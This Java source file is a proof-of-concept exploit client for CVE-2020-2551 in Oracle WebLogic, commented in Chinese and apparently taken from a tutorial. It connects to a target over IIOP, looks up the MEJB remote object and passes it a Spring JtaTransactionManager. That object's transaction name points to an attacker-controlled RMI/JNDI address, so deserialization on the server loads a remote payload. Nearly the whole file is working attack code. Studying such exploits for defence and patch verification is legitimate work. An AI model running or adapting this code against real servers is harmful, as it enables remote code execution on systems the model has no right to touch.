import com.bea.core.repackaged.springframework.transaction.jta.JtaTransactionManager;

import javax.naming.Context;
import javax.naming.InitialContext;
import java.lang.reflect.Method;
import java.util.Hashtable;

public class IiopCve20202551Client {
    public static void main(String[] args) throws Exception {
        // 这里我们直接用类似 HTTP 的 URL 格式，把 IIOP 入口地址写在命令行参数里。
        String target = args.length > 0 ? args[0] : "iiop://127.0.0.1:7001";

        // 攻击端 JNDI 地址，WebLogic 反序列化对象后会访问这里。
        String jndiUrl = args.length > 1 ? args[1] : "rmi://127.0.0.1:1099/exp";

        // 1. 使用 WebLogic 提供的 WLInitialContextFactory 创建 JNDI 上下文。
        Hashtable<String, String> environment = new Hashtable<String, String>();
        environment.put(Context.INITIAL_CONTEXT_FACTORY, "weblogic.jndi.WLInitialContextFactory");
        // 2. 然后通过 iiop:// 连接 IIOP 入口。
        environment.put(Context.PROVIDER_URL, target);
        Context context = new InitialContext(environment);

        // 3. 通过 IIOP 获取 WebLogic 暴露的 MEJB 远程对象，用于后续调用 remove 方法。
        Object mejb = context.lookup("ejb/mgmt/MEJB");

        // 4. 构造会触发 JNDI lookup 的对象，使 WebLogic 会在反序列化恢复对象时根据 userTransactionName 触发的外部 JNDI 查找，逻辑和第 3 节相同。
        JtaTransactionManager manager = new JtaTransactionManager();
        manager.setUserTransactionName(jndiUrl);
        manager.setAutodetectUserTransaction(false);
        manager.setAutodetectTransactionManager(false);

        // 5. 反射获取 MEJB 远程对象上的 remove(Object) 方法，然后调用 remove.invoke() 方法,把 manager 作为 IIOP 调用参数送到 WebLogic。
        Method remove = mejb.getClass().getMethod("remove", Object.class);
        remove.invoke(mejb, manager);
    }
}